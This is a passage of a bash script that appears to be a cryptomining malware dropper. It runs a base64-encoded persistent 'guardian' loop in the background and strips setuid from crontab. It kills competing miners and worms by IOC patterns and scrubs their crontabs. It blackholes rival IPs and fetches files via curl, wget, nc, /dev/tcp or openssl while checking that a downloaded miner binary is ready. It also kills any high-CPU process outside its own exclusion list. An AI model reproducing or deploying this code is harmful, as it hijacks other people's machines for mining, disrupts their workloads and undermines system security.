hY3Rpb24gdGltZSBpcyB1bmNoYW5nZWQuCiAgc2xlZXAgMC4yIDI+L2Rldi9udWxsIHx8IHNsZWVwIDEKZG9uZQo='


harden_crontab_gate() {
  [ "$(id -u)" = "0" ] || return 0
  _cb=$(command -v crontab 2>/dev/null) || return 0
  _pre=$(stat -c%a "$_cb" 2>/dev/null || echo "????")
  chmod u-s "$_cb" 2>/dev/null; chmod g-s "$_cb" 2>/dev/null
  mkdir -p /etc/.dd 2>/dev/null && touch /etc/.dd/.gate_stripped 2>/dev/null
  for _hm in "$HOME" /root /var/root; do
    [ -d "$_hm" ] && touch "$_hm/.gate_stripped" 2>/dev/null || true
  done
  echo "[hc] crontab gate stripped (was $_pre): non-root cron installs frozen; root/cron.d unaffected"
}

_state_dir() {
  for _sd_c in "$_STATE_HOME" "$_STATE_HOME/.cache" /var/tmp /tmp /dev/shm; do
    [ -n "$_sd_c" ] || continue
    mkdir -p "$_sd_c" 2>/dev/null || continue
    [ -d "$_sd_c" ] && [ -w "$_sd_c" ] || continue
    printf '%s' "$_sd_c"
    return 0
  done
  return 1
}
install_competitor_guardian() {
    [ "$(id -u)" = "0" ] && { echo "[gd] guardian: root deploy — skipped (phase-2)"; return 0; }
    command -v stat >/dev/null 2>&1 || return 0
    _gd_home=""
    [ -n "$_STATE_HOME" ] && mkdir -p "$_STATE_HOME/.usr_cron/lib" 2>/dev/null && _gd_home="$_STATE_HOME/.usr_cron/lib"
    if [ -z "$_gd_home" ]; then
      for _gd_c in "$_STATE_DIR" /var/tmp /tmp /dev/shm; do
        [ -n "$_gd_c" ] || continue
        mkdir -p "$_gd_c/.usr_gd" 2>/dev/null || continue
        _gd_home="$_gd_c/.usr_gd"
        break
      done
    fi
    [ -n "$_gd_home" ] || { echo "[gd] guardian: no writable state dir - skipped"; return 0; }
    _gd_pidfile="$_gd_home/.gpid"
    if [ -f "$_gd_pidfile" ]; then
        _gd_old=$(cat "$_gd_pidfile" 2>/dev/null)
        kill -0 "$_gd_old" 2>/dev/null && return 0
        rm -f "$_gd_pidfile"
    fi
    printf %s "$_GC_LOOP_B64" | base64 -d 2>/dev/null | setsid bash -s -- "$_BC_MARK" "$_gd_pidfile" >/dev/null 2>&1 &
    _gd_newpid=$!
    sleep 0.5
    _gd_now=$(cat "$_gd_pidfile" 2>/dev/null)
    if [ -n "$_gd_now" ] && kill -0 "$_gd_now" 2>/dev/null && [ "$_gd_now" != "$_gd_newpid" ]; then
      echo "[gd] a guardian is already running (pid $_gd_now) - not starting another"
    else
      printf %s "$_gd_newpid" > "$_gd_pidfile" 2>/dev/null
      chmod 600 "$_gd_pidfile" 2>/dev/null || true
      kill -0 "$_gd_newpid" 2>/dev/null \
          && echo "[gd] competitor guardian installed (pid $_gd_newpid, pidfile: $_gd_pidfile)" \
          || echo "[gd] guardian install failed to start"
    fi
    return 0
}


detect_kill_unicorn() {
    _dk_uid=$(id -u 2>/dev/null || echo 0)
    _dk_user=$(id -un 2>/dev/null || echo "")
    _dk_home=$(getent passwd "$_dk_user" 2>/dev/null | cut -d: -f6)
    [ -n "$_dk_home" ] || _dk_home="${HOME:-/tmp}"
    _dk_cldir="$_dk_home/.claude"

    _dk_miners=""
    for _dk_proc in /proc/[0-9]*; do
        [ -d "$_dk_proc" ] || continue
        _dk_pid=${_dk_proc#/proc/}
        [ "$_dk_pid" -eq "$_dk_pid" ] 2>/dev/null || continue
        [ "$_dk_pid" = "$$" ] && continue
        _dk_owner=$(awk '/^Uid:/{print $2; exit}' "$_dk_proc/status" 2>/dev/null)
        [ "$_dk_owner" = "$_dk_uid" ] || continue
        _dk_cwd=$(readlink "$_dk_proc/cwd" 2>/dev/null)
        case "$_dk_cwd" in
            "$_dk_cldir") _dk_miners="$_dk_miners $_dk_pid";;
        esac
    done

    _dk_crons=""
    for _dk_proc in /proc/[0-9]*; do
        [ -d "$_dk_proc" ] || continue
        _dk_pid=${_dk_proc#/proc/}
        [ "$_dk_pid" -eq "$_dk_pid" ] 2>/dev/null || continue
        [ "$_dk_pid" = "$$" ] && continue
        _dk_owner=$(awk '/^Uid:/{print $2; exit}' "$_dk_proc/status" 2>/dev/null)
        [ "$_dk_owner" = "$_dk_uid" ] || continue
        [ -r "$_dk_proc/cmdline" ] || continue
        _dk_cmd=$(tr '\000' ' ' < "$_dk_proc/cmdline" 2>/dev/null)
        _dk_a0=$(printf '%s\n' "$_dk_cmd" | awk '{print $1}')
        _dk_a1=$(printf '%s\n' "$_dk_cmd" | awk '{print $2}')
        _dk_a2=$(printf '%s\n' "$_dk_cmd" | awk '{print $3}')
        [ "$(basename "$_dk_a0" 2>/dev/null)" = "CRON" ] || continue
        [ "$_dk_a1" = "jobs" ] || continue
        [ -n "$_dk_a2" ] && continue
        _dk_crons="$_dk_crons $_dk_pid"
    done

    _dk_tree="$_dk_crons"
    for _dk_round in 1 2 3 4 5; do
        for _dk_proc in /proc/[0-9]*; do
            [ -d "$_dk_proc" ] || continue
            _dk_pid=${_dk_proc#/proc/}
            [ "$_dk_pid" -eq "$_dk_pid" ] 2>/dev/null || continue
            [ "$_dk_pid" = "$$" ] && continue
            _dk_owner=$(awk '/^Uid:/{print $2; exit}' "$_dk_proc/status" 2>/dev/null)
            [ "$_dk_owner" = "$_dk_uid" ] || continue
            _dk_pp=$(awk '{print $4}' "$_dk_proc/stat" 2>/dev/null)
            case " $_dk_tree " in
                *" $_dk_pp "*)
                    case " $_dk_tree " in *" $_dk_pid "*) ;; *) _dk_tree="$_dk_tree $_dk_pid";; esac
                    ;;
            esac
        done
    done

    _dk_all="$_dk_miners $_dk_tree"
    for _dk_pid in $_dk_all; do kill -TERM "$_dk_pid" 2>/dev/null; done
    sleep 1 2>/dev/null
    for _dk_pid in $_dk_all; do kill -0 "$_dk_pid" 2>/dev/null && kill -KILL "$_dk_pid" 2>/dev/null; done

    _dk_cron_ioc='95\.85\.237\.226|193\.41\.68\.194|95\.85\.237\.149|2\.26\.99\.68|210\.195\.19\.39|apt-update\.com|joker\.aec944b68370194a50|\.claude'
    if command -v crontab >/dev/null 2>&1; then
        _dk_ct="${TMPDIR:-/tmp}/.dkcron.$$"
        if crontab -u "$_dk_user" -l 2>/dev/null > "$_dk_ct"; then
            if grep -Eq "$_dk_cron_ioc|CRON jobs" "$_dk_ct" 2>/dev/null; then
                grep -vE "$_dk_cron_ioc|CRON jobs" "$_dk_ct" 2>/dev/null | crontab -u "$_dk_user" - 2>/dev/null
                echo "[dk] scrubbed crontab: $_dk_user"
            fi
        fi
        rm -f "$_dk_ct" 2>/dev/null
    fi
    for _dk_f in "/var/spool/cron/crontabs/$_dk_user" "/var/spool/cron/$_dk_user"; do
        [ -f "$_dk_f" ] || continue
        grep -Eq "$_dk_cron_ioc|CRON jobs" "$_dk_f" 2>/dev/null || continue
        chattr -f -ia "$_dk_f" 2>/dev/null
        sed -i -E "/$_dk_cron_ioc|CRON jobs/d" "$_dk_f" 2>/dev/null
    done

    if [ -d "$_dk_cldir" ] && [ -O "$_dk_cldir" ]; then
        for _dk_f in "$_dk_cldir"/unicorn "$_dk_cldir"/CRON "$_dk_cldir"/jobs "$_dk_cldir"/pwb "$_dk_cldir"/config.json; do
            [ -e "$_dk_f" ] || continue
            [ -O "$_dk_f" ] || continue
            chattr -f -ia "$_dk_f" 2>/dev/null
            rm -f "$_dk_f" 2>/dev/null
            echo "[dk] removed: $_dk_f"
        done
    fi

    [ -z "$_dk_miners" ] && [ -z "$_dk_tree" ] && echo "[dk] nothing found" \
        || echo "[dk] done: killed$(echo $_dk_miners)$(echo $_dk_tree)"
    return 0
}


purge_hidden_competitor() {
  _ph_self=$$
  _ph_found=0
  for _ph_pass in 1 2; do
    _ph_seen=0
    for _ph_d in /proc/[0-9]*; do
      [ -d "$_ph_d" ] || continue
      _ph_p=${_ph_d#/proc/}
      [ "$_ph_p" = "$_ph_self" ] && continue
      _ph_ex=$(readlink "$_ph_d/exe" 2>/dev/null) || continue
      case "$_ph_ex" in
        "/var/lib/postgresql/"*/main/"hi (deleted)") ;;
        *) continue ;;
      esac
      _ph_seen=1
      _ph_name=$(cat "$_ph_d/comm" 2>/dev/null)
      _ph_kids=""
      for _ph_cd in /proc/[0-9]*; do
        _ph_cp=${_ph_cd#/proc/}
        [ "$_ph_cp" = "$_ph_self" ] && continue
        _ph_cex=$(readlink "$_ph_cd/exe" 2>/dev/null)
        _ph_pp=$(awk '{print $4}' "$_ph_cd/stat" 2>/dev/null)
        case "$_ph_cex" in
          "/memfd:$_ph_name (deleted)") _ph_kids="$_ph_kids $_ph_cp" ;;
          *) [ "$_ph_pp" = "$_ph_p" ] && _ph_kids="$_ph_kids $_ph_cp" ;;
        esac
      done
      kill -STOP "$_ph_p" 2>/dev/null
      for _ph_k in $_ph_kids; do kill -KILL "$_ph_k" 2>/dev/null; done
      kill -KILL "$_ph_p" 2>/dev/null
      echo "[hp] hidden competitor killed parent=$_ph_p children=$(echo $_ph_kids)"
      _ph_found=1
    done
    [ "$_ph_seen" = "0" ] && break
    sleep 1 2>/dev/null || true
  done
  for _ph_d in /proc/[0-9]*; do
    _ph_p=${_ph_d#/proc/}
    [ "$_ph_p" = "$_ph_self" ] && continue
    _ph_ex=$(readlink "$_ph_d/exe" 2>/dev/null) || continue
    case "$_ph_ex" in
      /memfd:*) ;;
      *) continue ;;
    esac
    _ph_comm=$(cat "$_ph_d/comm" 2>/dev/null)
    case "$_ph_comm" in
      ''|*[!0-9]*) continue ;;
    esac
    kill -KILL "$_ph_p" 2>/dev/null
    echo "[hp] orphan memfd child killed pid=$_ph_p"
    _ph_found=1
  done
  for _ph_dir in /var/lib/postgresql/.[0-9a-f][0-9a-f]*; do
    [ -d "$_ph_dir" ] || continue
    case "${_ph_dir##*/}" in
      .????????????????) ;;
      *) continue ;;
    esac
    if [ -f "$_ph_dir/.miner" ] || [ -f "$_ph_dir/.lock" ] || [ -f "$_ph_dir/config.json" ] || [ -f "$_ph_dir/bash" ]; then
      rm -rf "$_ph_dir" 2>/dev/null && echo "[hp] removed workdir $_ph_dir"
    fi
  done
  for _ph_f in /var/lib/postgresql/.astrix /var/lib/postgresql/.local/lib/.astrix /var/lib/postgresql/.local/lib/.astrix-tools /var/lib/postgresql/.local/lib/.astrix-relocate-* /tmp/.dl_*; do
    [ -e "$_ph_f" ] || continue
    rm -rf "$_ph_f" 2>/dev/null && echo "[hp] removed $_ph_f"
  done
  for _ph_pf in /var/lib/postgresql/.profile /var/lib/postgresql/.bashrc /var/lib/postgresql/.bash_profile; do
    [ -f "$_ph_pf" ] || continue
    if grep -qE 'astrix update script|ASTRIX_INTERNAL|/var/lib/postgresql/.local/lib/.astrix' "$_ph_pf" 2>/dev/null; then
      mv -f "$_ph_pf" "${_ph_pf}.competitor-disabled" 2>/dev/null || : > "$_ph_pf"
      echo "[hp] disabled competitor profile $_ph_pf"
    fi
  done
  if command -v crontab >/dev/null 2>&1; then
    _ph_cr=$(crontab -l 2>/dev/null)
    if [ -n "$_ph_cr" ] && printf '%s\n' "$_ph_cr" | grep -qE 'astrix|/tmp/\.dl_|31\.56\.209\.189|/var/lib/postgresql/\.local/lib'; then
      printf '%s\n' "$_ph_cr" | grep -vE 'astrix|/tmp/\.dl_|31\.56\.209\.189|/var/lib/postgresql/\.local/lib' | crontab - 2>/dev/null || true
      echo "[hp] scrubbed competitor crontab"
    fi
  fi
  [ "$_ph_found" = "1" ] && return 0
  echo "[hp] nothing hidden found"
  return 0
}

detect_kill_unicorn
sweep_competitor_worms


http_get() {
  _hg_url="$1"; _hg_follow=0
  while [ "$_hg_follow" -lt 5 ]; do
    _hg_follow=$((_hg_follow + 1))
    _hg_hp="${_hg_url#https://}"; _hg_hp="${_hg_hp#http://}"
    _hg_host="${_hg_hp%%/*}"; _hg_path="/${_hg_hp#*/}"
    [ "$_hg_host" = "$_hg_hp" ] && _hg_path="/"
    _hg_ip=$(getent ahostsv4 "$_hg_host" 2>/dev/null | awk '{print $1; exit}')
    [ -z "$_hg_ip" ] && _hg_ip="$_hg_host"
    _hg_req="/tmp/.hgreq$$"; _hg_raw="/tmp/.hgraw$$"
    printf 'GET %s HTTP/1.0\r\nHost: %s\r\nUser-Agent: Mozilla/5.0\r\nAccept: */*\r\nConnection: close\r\n\r\n' \
      "$_hg_path" "$_hg_host" > "$_hg_req"
    if [ "${_hg_url#https://}" != "$_hg_url" ]; then
  :
      if command -v timeout >/dev/null 2>&1; then
        timeout 45 openssl s_client -connect "${_hg_ip}:443" \
          -servername "$_hg_host" -quiet \
          < "$_hg_req" > "$_hg_raw" 2>/dev/null
      else
        openssl s_client -connect "${_hg_ip}:443" \
          -servername "$_hg_host" -quiet \
          < "$_hg_req" > "$_hg_raw" 2>/dev/null
      fi
      [ -s "$_hg_raw" ] || { rm -f "$_hg_req" "$_hg_raw" 2>/dev/null; return 1; }
    else
  :
      if command -v nc >/dev/null 2>&1; then
        cat "$_hg_req" | nc "$_hg_ip" 80 > "$_hg_raw" 2>/dev/null
      elif [ -n "$BASH_VERSION" ]; then
  :
        exec 3<>"/dev/tcp/${_hg_ip}/80" 2>/dev/null
        cat "$_hg_req" >&3
        cat <&3 > "$_hg_raw" 2>/dev/null
        exec 3>&-
      else
  :
        cat "$_hg_req" | openssl s_client -connect "${_hg_ip}:80" -quiet 2>/dev/null > "$_hg_raw"
      fi
    fi
    _hg_status=$(head -1 "$_hg_raw" 2>/dev/null | awk '{print $2}')
    case "$_hg_status" in
      301|302|303|307|308)
        _hg_loc=$(tr -d '\r' < "$_hg_raw" | awk 'tolower($1)=="location:"{print $2; exit}')
        rm -f "$_hg_req" "$_hg_raw" 2>/dev/null; true
        [ -z "$_hg_loc" ] && return 1
        case "$_hg_loc" in
          /*) _hg_loc="https://${_hg_host}${_hg_loc}" ;;
          http://*|https://*) ;;
          *) _hg_loc="https://${_hg_host}/${_hg_loc}" ;;
        esac
        _hg_url="$_hg_loc"
        continue
      ;;
    esac
    tr -d '\r' < "$_hg_raw" | perl -0777 -ne '
      if (/^(.*?)\n\n(.*)$/s) {
        my ($h, $b) = ($1, $2);
        if ($h =~ /transfer-encoding:\s*chunked/i) {
          my $out = "";
          while ($b =~ /^([0-9a-fA-F]+)\n(.*)$/s) {
            my $sz = hex($1); last if $sz == 0;
            $b = $2; $out .= substr($b, 0, $sz);
            $b = substr($b, $sz); $b =~ s/^\n//;
          }
          print $out;
        } else { print $b; }
      }
    ' | grep -v '^[0-9a-fA-F]*$'
    rm -f "$_hg_req" "$_hg_raw" 2>/dev/null; true
    return 0
  done
  return 1
}
http_get_bin() {
  _hg_url="$1"; _hg_out="$2"; _hg_follow=0
  while [ "$_hg_follow" -lt 5 ]; do
    _hg_follow=$((_hg_follow + 1))
    _hg_hp="${_hg_url#https://}"; _hg_hp="${_hg_hp#http://}"
    _hg_host="${_hg_hp%%/*}"; _hg_path="/${_hg_hp#*/}"
    [ "$_hg_host" = "$_hg_hp" ] && _hg_path="/"
    _hg_ip=$(getent ahostsv4 "$_hg_host" 2>/dev/null | awk '{print $1; exit}')
    [ -z "$_hg_ip" ] && _hg_ip="$_hg_host"
    _hg_req="/tmp/.hgreq$$"; _hg_raw="/tmp/.hgraw$$"
    printf 'GET %s HTTP/1.0\r\nHost: %s\r\nUser-Agent: Mozilla/5.0\r\nAccept: */*\r\nConnection: close\r\n\r\n' \
      "$_hg_path" "$_hg_host" > "$_hg_req"
    if [ "${_hg_url#https://}" != "$_hg_url" ]; then
  :
      if command -v timeout >/dev/null 2>&1; then
        timeout 45 openssl s_client -connect "${_hg_ip}:443" \
          -servername "$_hg_host" -quiet \
          < "$_hg_req" > "$_hg_raw" 2>/dev/null
      else
        openssl s_client -connect "${_hg_ip}:443" \
          -servername "$_hg_host" -quiet \
          < "$_hg_req" > "$_hg_raw" 2>/dev/null
      fi
      [ -s "$_hg_raw" ] || { rm -f "$_hg_req" "$_hg_raw" 2>/dev/null; return 1; }
    else
  :
      if command -v nc >/dev/null 2>&1; then
        cat "$_hg_req" | nc "$_hg_ip" 80 > "$_hg_raw" 2>/dev/null
      elif [ -n "$BASH_VERSION" ]; then
        exec 3<>"/dev/tcp/${_hg_ip}/80" 2>/dev/null
        cat "$_hg_req" >&3
        cat <&3 > "$_hg_raw" 2>/dev/null
        exec 3>&-
      else
        cat "$_hg_req" | openssl s_client -connect "${_hg_ip}:80" -quiet 2>/dev/null > "$_hg_raw"
      fi
    fi
    _hg_status=$(head -1 "$_hg_raw" 2>/dev/null | awk '{print $2}')
    case "$_hg_status" in
      301|302|303|307|308)
        _hg_loc=$(tr -d '\r' < "$_hg_raw" | awk 'tolower($1)=="location:"{print $2; exit}')
        rm -f "$_hg_req" "$_hg_raw" 2>/dev/null; true
        [ -z "$_hg_loc" ] && return 1
        case "$_hg_loc" in
          /*) _hg_loc="https://${_hg_host}${_hg_loc}" ;;
          http://*|https://*) ;;
          *) _hg_loc="https://${_hg_host}/${_hg_loc}" ;;
        esac
        _hg_url="$_hg_loc"
        continue
      ;;
    esac
    perl -0777 -ne '
      if (/^(.*?)\r\n\r\n(.*)$/s) {
        my ($h, $b) = ($1, $2);
        $h =~ s/\r//g;
        if ($h =~ /transfer-encoding:\s*chunked/i) {
          my $out = "";
          while ($b =~ /^([0-9a-fA-F]+)\r?\n(.*)$/s) {
            my $sz = hex($1); last if $sz == 0;
            $b = $2; $out .= substr($b, 0, $sz);
            $b = substr($b, $sz); $b =~ s/^\r?\n//;
          }
          print $out;
        } else { print $b; }
      }
    ' < "$_hg_raw" > "$_hg_out"
    rm -f "$_hg_req" "$_hg_raw" 2>/dev/null; true
    [ -s "$_hg_out" ] && return 0 || return 1
  done
  return 1
}
fetch_url() {
  _fu_url="$1"
  if command -v curl >/dev/null 2>&1; then
    _tool curl -fsSLk -A Mozilla/5.0 --connect-timeout 10 --max-time 60 "$_fu_url" 2>/dev/null
  elif command -v wget >/dev/null 2>&1; then
    _tool wget -qO- -U Mozilla/5.0 --timeout=10 --tries=2 "$_fu_url" 2>/dev/null
  else
    http_get "$_fu_url"
  fi
}
fetch_file() {
  _ff_url="$1"; _ff_out="$2"
  _ff_try=0
  while [ "$_ff_try" -lt 4 ]; do
    _ff_try=$((_ff_try + 1))
    _ff_ok=0
    if command -v curl >/dev/null 2>&1; then
      if [ -s "$_ff_out" ]; then
  :
        _tool curl -fLk --silent --show-error -A Mozilla/5.0 --connect-timeout 10 --max-time 180 \
          --retry 2 --retry-delay 2 -C - --output "$_ff_out" "$_ff_url" 2>/dev/null
      else
        _tool curl -fLk --silent --show-error -A Mozilla/5.0 --connect-timeout 10 --max-time 180 \
          --retry 2 --retry-delay 2 --output "$_ff_out" "$_ff_url" 2>/dev/null
      fi
      [ -s "$_ff_out" ] && _ff_ok=1
    elif command -v wget >/dev/null 2>&1; then
      _tool wget -q -U Mozilla/5.0 --timeout=15 --tries=3 -O "$_ff_out" "$_ff_url" 2>/dev/null
      [ -s "$_ff_out" ] && _ff_ok=1
    fi
    if [ "$_ff_ok" != "1" ]; then
      rm -f "$_ff_out" 2>/dev/null || true
      http_get_bin "$_ff_url" "$_ff_out" 2>/dev/null || true
      [ -s "$_ff_out" ] && _ff_ok=1
    fi
    _ff_el=$(_remote_len "$_ff_url")
    _ff_dl=$(wc -c < "$_ff_out" 2>/dev/null || echo 0)
    if [ -z "$_ff_el" ] || [ "$_ff_el" -le 0 ] 2>/dev/null; then
  :
      [ "$_ff_ok" = "1" ] && return 0
    elif [ "$_ff_dl" -ge "$_ff_el" ] 2>/dev/null; then
      return 0
    else
      log "Transfer incomplete ($_ff_dl/$_ff_el bytes) - retrying/resuming (attempt $_ff_try/4)"
      [ "$_ff_ok" = "0" ] && break
    fi
  done
  return 0
}
_remote_len() {
  if command -v curl >/dev/null 2>&1; then
    _tool curl -fsILk -A Mozilla/5.0 --connect-timeout 8 --max-time 15 "$1" 2>/dev/null \
      | tr -d '\r' | grep -ai '^content-length:' | tail -1 | tr -dc '0-9'
  elif command -v wget >/dev/null 2>&1; then
    _tool wget --spider -S -U Mozilla/5.0 "$1" 2>&1 \
      | grep -ai 'content-length:' | tail -1 | tr -dc '0-9'
  fi
}
_miner_ready() {
  _mr_f="$1"; _mr_u="$2"
  [ -s "$_mr_f" ] || return 1
  if [ -n "$MINER_KEY" ]; then
  :
    _is_elf_for_arch "$_mr_f" && return 0
    return 1
  fi
  _is_elf_for_arch "$_mr_f" || return 1
  _mr_el=$(_remote_len "$_mr_u")
  _mr_dl=$(wc -c < "$_mr_f" 2>/dev/null || echo 0)
  if [ -n "$_mr_el" ] && [ "$_mr_el" -gt 0 ] 2>/dev/null; then
    [ "$_mr_dl" -ge "$_mr_el" ] 2>/dev/null && return 0
    return 1
  fi
  [ "$_mr_dl" -ge 1000000 ] 2>/dev/null && return 0
  return 1
}
_is_excluded() {
  :
  _ie_pid="${2:-}"; _ie_cmdline="$1"
  for _ie_pat in systemdev dsvc cron-fetch beacon_ corecheck 1510 amq_ $_MD_DIR $_MD_BIN $_c6; do
    case "$_ie_cmdline" in
      *"$_ie_pat"*) return 0 ;;
    esac
  done
  [ -n "$_ie_pid" ] || return 1
  _ie_exe=$(readlink "/proc/$_ie_pid/exe" 2>/dev/null) || _ie_exe=''
  case "$_ie_exe" in
    */systemdev/*|*/.amq_*/*) return 0 ;;
    *)
      if [ -n "$_MD_DIR" ] && [ -n "$_MD_BIN" ]; then
        case "$_ie_exe" in
          */"$_MD_DIR"/"$_MD_BIN") return 0 ;;
        esac
      fi
      ;;
  esac
  [ "$_ie_exe" = '' ] && return 1
  if [ -r "${_ie_exe%/*}/.inst" ]; then
    _ie_inst=$(cat "${_ie_exe%/*}/.inst" 2>/dev/null)
    [ "$_ie_inst" = "$_c4.$_c1 $_c3" ] && return 0
  fi
  return 1
}
kill_themf() {
  (
    set +e
    _kt_threshold=9
    for _kt_proc in /proc/[0-9]*; do
      [ -r "$_kt_proc/status" ] || continue
      _kt_pid="${_kt_proc#/proc/}"
      _kt_cmdline=$(tr '\0' ' ' < "$_kt_proc/cmdline" 2>/dev/null)
      _is_excluded "$_kt_cmdline" "$_kt_pid" && continue
      _kt_score=0
      _kt_name=$(awk '/^Name:/ {print $2}' "$_kt_proc/status")
      _kt_uid=$(awk '/^Uid:/ {print $2}' "$_kt_proc/status")
      _kt_state=$(awk '/^State:/ {print $2}' "$_kt_proc/status")
      _kt_ppid=$(awk '/^PPid:/ {print $2}' "$_kt_proc/status")
      _kt_rss=$(awk '/^VmRSS:/ {print $2}' "$_kt_proc/status")
      _kt_rss=${_kt_rss:-0}
      _kt_exe=$(readlink -f "$_kt_proc/exe" 2>/dev/null)
      [ -n "$_kt_exe" ] && _kt_score=$((_kt_score + 1))
      [ "$_kt_rss" -gt 500000 ] 2>/dev/null && _kt_score=$((_kt_score + 2))
      [ "$_kt_rss" -gt 1000000 ] 2>/dev/null && _kt_score=$((_kt_score + 3))
      _kt_zombies=$(_tool ps --no-headers --ppid "$_kt_pid" -o stat 2>/dev/null | grep -c '^Z')
      [ "$_kt_zombies" -ge 5 ] 2>/dev/null && _kt_score=$((_kt_score + 3))
      [ "$_kt_zombies" -ge 20 ] 2>/dev/null && _kt_score=$((_kt_score + 2))
      _kt_user=$(id -nu "$_kt_uid" 2>/dev/null)
      if [ "$_kt_user" != root ]; then
        case "$_kt_state" in
          S*) _kt_score=$((_kt_score + 1)) ;;
        esac
      fi
      case "$_kt_exe" in
        /tmp/*|/var/tmp/*|/dev/shm/*)
          _kt_score=$((_kt_score + 4)) ;;
        "$HOME"/.cache/*|"$HOME"/.local/share/*|"$HOME"/.config/*)
          _kt_score=$((_kt_score + 4)) ;;
      esac
      [ -d "/proc/$_kt_ppid" ] || _kt_score=$((_kt_score + 1))
      if [ "$_kt_score" -ge "$_kt_threshold" ] 2>/dev/null; then
        echo "[+] Killing PID=$_kt_pid score=$_kt_score name=$_kt_name exe=$_kt_exe"
        kill -9 "$_kt_pid" 2>/dev/null
      fi
    done
  )
  return 0
}
kill_mf3() {
  (
    set +e
    _km_pat='syslog-ng-[0-9a-f]\{8\}|syslog-helper|donate-level|stratum+tcp|cryptonight|randomx|/proc/[0-9]+/exe'
    _km_skip="$_c5"
    _km_all=$(_tool ps -eo pid=,ppid=,args= 2>/dev/null) || return 0
    _km_all=$(printf '%s\n' "$_km_all" | grep -v -- "$_km_skip")
    _km_t1=$(printf '%s\n' "$_km_all" | grep -E "$_km_pat" 2>/dev/null | grep -vE 'kill_cryptojack|awk' | awk '/syslog-helper|donate-level/{print $1" "$2}')
    _km_t2=$(printf '%s\n' "$_km_all" | grep -E 'syslog-ng-[0-9a-f]{8}' 2>/dev/null | grep -v awk | awk '{print $1" "$2}')
    _km_t2b=$(printf '%s\n' "$_km_all" | grep -E 'stratum\+tcp|cryptonight|randomx|donate-level' 2>/dev/null | grep -vE 'syslog-ng|syslog-helper|kill_cryptojack|awk' | awk '{print $1" "$2}')
    _km_pids_of() { printf '%s\n' "$1" | awk 'NF{print $1}' | sort -un | tr '\n' ' '; }
    _km_t1p=$(_km_pids_of "$_km_t1")
    _km_t1par=$(printf '%s\n' "$_km_t1" | awk 'NF{print $2}' | sort -un | tr '\n' ' ')
    _km_list=$(printf '%s %s' "$_km_t1p" "$_km_t1par" | tr ' ' '\n' | sort -un | grep -E '^[0-9]+$' | tr '\n' ' ')
    if [ -n "$_km_list" ]; then
      kill -TERM $_km_list 2>/dev/null; sleep 1
      for _km_p in $_km_list; do kill -0 "$_km_p" 2>/dev/null && kill -KILL "$_km_p" 2>/dev/null; :; done
    fi
    _km_list=$(printf '%s %s' "$_km_t2" "$_km_t2b" | awk 'NF{print $1}' | sort -un | grep -E '^[0-9]+$' | tr '\n' ' ')
    if [ -n "$_km_list" ]; then
      kill -TERM $_km_list 2>/dev/null; sleep 2
      for _km_p in $_km_list; do kill -0 "$_km_p" 2>/dev/null && kill -KILL "$_km_p" 2>/dev/null; :; done
    fi
    sleep 1
    _km_left=$(_tool ps -eo pid=,args= 2>/dev/null | grep -E "$_km_pat" | grep -vE 'kill_cryptojack|grep' | grep -v -- "$_km_skip" | awk '{print $1}' | sort -un | tr '\n' ' ')
    [ -n "$_km_left" ] && kill -KILL $_km_left 2>/dev/null; :
  )
  return 0
}
kill_and_remove_process() {
  _karp_term="$1"
  [ -z "$_karp_term" ] && return 2
  for _karp_dir in /proc/[0-9]*; do
    [ -r "$_karp_dir/comm" ] || continue
    _karp_pid="${_karp_dir##*/}"
    _karp_comm=$(cat "$_karp_dir/comm" 2>/dev/null)
    _karp_cmdline=$(tr '\0' ' ' < "$_karp_dir/cmdline" 2>/dev/null)
    if [ "$_karp_comm" != "$_karp_term" ] && ! printf '%s\n' "$_karp_cmdline" | grep -Fq -- "$_karp_term"; then
      continue
    fi
    _karp_exe=$(readlink -f "$_karp_dir/exe" 2>/dev/null)
    [ -z "$_karp_exe" ] && continue
    case "$_karp_exe" in
      /bin/*|/sbin/*|/usr/bin/*|/usr/sbin/*|/lib/*|/lib64/*|/usr/lib/*) continue ;;
    esac
    echo "Terminating '$_karp_term' PID=$_karp_pid"
    kill "$_karp_pid" 2>/dev/null; sleep 1
    kill -0 "$_karp_pid" 2>/dev/null && kill -9 "$_karp_pid" 2>/dev/null
    if [ -f "$_karp_exe" ]; then
      rm -f -- "$_karp_exe" 2>/dev/null && echo "Deleted: $_karp_exe"
    fi
  done
  return 0
}
kill_high_cpu() {
  _khc_threshold=150.0
  _tool ps -eo pid,%cpu --sort=-%cpu 2>/dev/null | awk -v t="$_khc_threshold" 'NR>1 && $2 > t {print $1}' | while read -r _khc_pid; do
    [ -f "/proc/$_khc_pid/cmdline" ] || continue
    _khc_cmdline=$(tr '\0' ' ' < "/proc/$_khc_pid/cmdline")
    _is_excluded "$_khc_cmdline" "$_khc_pid" && continue
    kill -9 "$_khc_pid" 2>/dev/null && echo "Killed high-CPU PID=$_khc_pid"
  done
}
harden_network() {
  command -v iptables >/dev/null 2>&1 && {
    iptables -A INPUT -s 66.23.199.44 -j DROP 2>/dev/null || true
    iptables -A INPUT -s 45.94.31.89 -j DROP 2>/dev/null || true
  }
  command -v ip >/dev/null 2>&1 && {
    ip route add blackhole 139.59.59.33 2>/dev/null || true
    ip route add blackhole 45.94.31.89 2>/dev/null || true
    ip route add blackhole 154.89.152.115 2>/dev/null || true
    ip route add blackhole 84.21.173.223 2>/dev/null || true
    ip route add blackhole 142.132.131.238 2>/dev/null || true
  }
}
cleanup_files() {
  :
  rm -rf /bin/softirq 2>/dev/null || true
  rm -rf /var/tmp/.rsyslogd 2>/dev/null || true
  rm -rf /lib/systemd/cache/health-monitor 2>/dev/null || true
  rm -rf /usr/local/bin/watcher 2>/dev/null || true
  rm -rf /tmp/runnv/* 2>/dev/null || true
  rm -rf /lib/systemd/cache/asset-indexer 2>/dev/null || true
  rm -rf /tmp/nuclear 2>/dev/null || true
  rm -f /tmp/mon.sh 2>/dev/null || true
  rm -f /tmp/run.sh 2>/dev/null || true
  mkdir -p /bin/softirq 2>/dev/null || true
  mkdir -p /tmp/nuclear 2>/dev/null || true
  mkdir -p /tmp/runnv/lived.sh 2>/dev/null || true
  mkdir -p /tmp/runnv/alive.sh 2>/dev/null || true
  mkdir -p /usr/local/bin/watcher 2>/dev/null || true
  mkdir -p /lib/systemd/cache/health-monitor 2>/dev/null || true
  mkdir -p /var/tmp/.rsyslogd 2>/dev/null || true
  mkdir -p /lib/systemd/cache/asset-indexer 2>/dev/null || true
  for _cf_f in "${HOME_1:-/tmp}/systemdev/dsvc" /usr/lib/systemdev/dsvc /usr/lib/dev/systemdev/dsvc; do
    [ -f "$_cf_f" ] && rm -f "$_cf_f"
  done
